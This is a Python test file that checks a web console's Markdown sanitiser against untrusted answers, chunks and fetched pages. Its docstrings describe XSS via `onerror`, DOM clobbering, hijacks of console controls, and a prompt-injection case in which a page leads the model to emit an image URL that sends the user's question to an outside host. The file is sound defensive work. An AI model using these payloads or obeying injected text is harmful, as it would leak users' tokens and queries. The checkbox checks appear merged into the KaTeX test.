"""The console renders untrusted Markdown (answers, chunk text, fetched pages, OCR output)
through one sanitising helper (webui/index.html safeMd / setMd).

marked has no sanitizer of its own. A note or a fetched web page that carries
`<img src=x onerror=...>` would otherwise run script in the console's origin, which the
Origin guard trusts, and which can read the stored API token. Grep-style, like the other
markup tests: the page cannot run without a browser.
"""
import re
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
HTML = (ROOT / "webui" / "index.html").read_text(encoding="utf-8")


def _function(name: str) -> str:
    start = re.search(rf"(?m)^function {name}\(", HTML).start()
    return HTML[start:HTML.index("\n}\n", start) + 2]


def test_marked_is_called_only_inside_the_sanitiser():
    calls = [m.start() for m in re.finditer(r"marked\.parse\(", HTML)]
    body = _function("safeMd")
    start = HTML.index(body)
    assert calls and all(start <= c < start + len(body) for c in calls), \
        "a marked.parse() outside safeMd() renders untrusted HTML unsanitised"
    # the one innerHTML assignment of marked's output is the inert template's
    assert [m.group(0) for m in re.finditer(r"\w+\.innerHTML\s*=\s*marked", HTML)] == ["t.innerHTML=marked"]


def test_the_sanitiser_parses_into_an_inert_template_before_attaching():
    body = _function("safeMd")
    assert 'document.createElement("template")' in body
    assert "t.content" in body
    # event handlers and script URLs are removed; executable elements are dropped
    assert "/^on/i.test(a.name)" in body
    assert "javascript|vbscript|data" in body
    drop = re.search(r'const MD_DROP="([^;]*);', HTML, re.S).group(1)
    for tag in ("script", "iframe", "object", "embed", "svg", "math", "form", "base", "meta", "style"):
        assert re.search(rf"\b{tag}\b", drop), tag
    assert "el.replaceChildren(safeMd(text))" in _function("setMd")


def test_every_rendered_sink_uses_setmd():
    assert "setMd(box,body)" in _function("previewFile") if re.search(r"(?m)^function previewFile\(", HTML) \
        else "setMd(box,body)" in HTML
    assert 'setMd(el,text||"")' in _function("renderAnswerBody")
    assert "setMd(el,s.text)" in _function("renderSourceBodies")
    assert "setMd(el,text)" in _function("osMd")


def test_cdn_scripts_are_pinned_by_integrity():
    for tag in re.findall(r"<(?:script|link)[^>]*cdn\.jsdelivr\.net[^>]*>", HTML):
        assert 'integrity="sha384-' in tag and 'crossorigin="anonymous"' in tag, tag
    csp = re.search(r'http-equiv="Content-Security-Policy"\s+content="([^"]+)"', HTML).group(1)
    assert "object-src 'none'" in csp and "base-uri 'self'" in csp


def _csp() -> dict:
    """The meta policy as {directive: [sources]}."""
    raw = re.search(r'http-equiv="Content-Security-Policy"\s+content="([^"]+)"', HTML).group(1)
    return {d.split()[0]: d.split()[1:] for d in raw.split(";") if d.strip()}


def test_remote_images_become_chips_and_the_csp_loads_only_local_ones():
    """An answer is re-rendered on every streamed delta, so an image in it loads mid-stream with
    no click: a note or fetched page that gets the model to write ![](https://host/l?d=<question>)
    would send the question away. Only inline rasters and this page's own blob: URLs stay images;
    every other src becomes osMd's figure chip, a link the user can click when it is a web address."""
    body = _function("safeMd")
    assert r"const MD_IMG_INLINE=/^(data:image\/(png|jpe?g|gif|webp);|blob:)/i;" in HTML
    assert "MD_IMG_INLINE.test(v)" in body                    # the attribute loop keeps the same srcs
    images = body[body.index('querySelectorAll("img")'):]
    assert 'img.getAttribute("src")' in images and "if(MD_IMG_INLINE.test(src)){" in images
    # a kept image keeps only these: srcset outranks src and would load past the check
    assert "if(!/^(src|alt|title|width|height)$/i.test(a.name))img.removeAttribute(a.name);" in images
    # the chip is osMd's (same class, same icon), a new-tab link only for http(s) outside a link
    assert 's.className="chip"' in images and 'icon("image")' in images
    assert 's.className="chip"' in _function("osMd") and 'icon("image")' in _function("osMd")
    assert '/^https?:\\/\\//i.test(src)&&!img.closest("a")' in images
    assert 's.target="_blank";s.rel="noopener noreferrer"' in images and "img.replaceWith(s)" in images
    # the drop pass runs first: it removes <svg>, and the chip's icon is one
    assert body.index("querySelectorAll(MD_DROP)") < body.index('querySelectorAll("img")')
    # <picture><source srcset> and media would load past the <img> rule
    drop = re.search(r'const MD_DROP="([^;]*);', HTML, re.S).group(1)
    for tag in ("source", "track", "video", "audio"):
        assert re.search(rf"\b{tag}\b", drop), tag
    csp = _csp()
    assert csp["img-src"] == ["'self'", "data:", "blob:"]
    assert csp["media-src"] == ["'self'", "blob:"]
    # default-src would also cut the font CSS, KaTeX, inline styles, the PDF frames and :8051 fetches
    assert "default-src" not in csp


def test_style_id_and_name_never_survive():
    """style carries image-set() fetches and position:fixed overlays past any url( check; id and
    name clobber the page's globals (<img name="querySelector"> replaces document.querySelector,
    and every $() call with it); a table cell's background= loads an image with no click.
    marked itself emits none of them (tables use align=)."""
    body = _function("safeMd")
    assert "/^(style|id|name|background|for)$/i.test(a.name)" in body   # `for`: see the label test
    assert "expression\\(" not in body                        # no partial style check left to bypass


def test_data_attributes_and_page_classes_never_survive():
    """The page-wide click handler clicks whatever element a data-es-click names, so
    <a data-es-click="#token-forget"> in an answer, a chunk or a fetched page was a working console
    control, and a class such as qm-pop laid the page's own fixed overlay over it. Every data-* goes;
    class stays only as marked's own language-* on code/pre (review 0.36.x, item 8)."""
    body = _function("safeMd")
    assert "/^data-/i.test(a.name)" in body
    classes = body[body.index('querySelectorAll("[class]")'):]
    assert "/^(CODE|PRE)$/.test(n.tagName)" in classes and 'c.startsWith("language-")' in classes
    assert 'n.removeAttribute("class")' in classes
    # before the image pass, whose chips (and their icon) carry this page's own classes
    assert body.index('querySelectorAll("[class]")') < body.index('querySelectorAll("img")')


def test_a_label_can_never_point_at_a_console_control():
    """<label for="j-cancel"> in an answer, a chunk or a fetched page survived the sanitiser,
    and a click on it fired the console's own #j-cancel: a label activates the control its `for`
    names. `for` is the one attribute left on a surviving element that reaches another element by
    id (buttons, forms and dialogs are dropped; an input survives only as a rebuilt, disabled
    checkbox, so its form/list/popovertarget are gone with the rest of its attributes)."""
    body = _function("safeMd")
    attr_pass = body[body.index('t.content.querySelectorAll("*")'):]
    assert "/^(style|id|name|background|for)$/i.test(a.name)" in attr_pass


def test_katex_typesets_after_the_sanitiser():
    """Stripping classes is safe for math only because KaTeX's auto-render runs on the attached DOM
    AFTER setMd, never on marked's output before it: every renderMathInElement call follows one."""
    pairs = [(_function("renderAnswerBody"), 'setMd(el,text||"")'),
             (_function("renderSourceBodies"), "setMd(el,s.text)"),
             (_function("osMd"), "setMd(el,text)")]
    start = HTML.index("async function previewFile(")
    pairs.append((HTML[start:HTML.index("\n}\n", start)], "setMd(box,body)"))
    for src, call in pairs:
        assert src.index(call) < src.index("renderMathInElement("), call
    assert HTML.count("renderMathInElement(") == len(pairs)          # and there is no other call
    """GFM `- [x] done` / `- [ ] open` render as checkboxes, so input cannot be dropped wholesale:
    a checkbox stays, rebuilt from its checked state alone and always disabled; any other input goes."""
    drop = re.search(r'const MD_DROP="([^;]*);', HTML, re.S).group(1)
    assert not re.search(r"\binput\b", drop)
    body = _function("safeMd")
    boxes = body[body.index('querySelectorAll("input")'):]
    assert '(n.getAttribute("type")||"").toLowerCase()!=="checkbox"){n.remove();return}' in boxes
    assert 'const on=n.hasAttribute("checked");' in boxes
    assert "for(const a of [...n.attributes])n.removeAttribute(a.name);" in boxes
    assert 'n.setAttribute("type","checkbox");n.setAttribute("disabled","");if(on)n.setAttribute("checked","")' in boxes
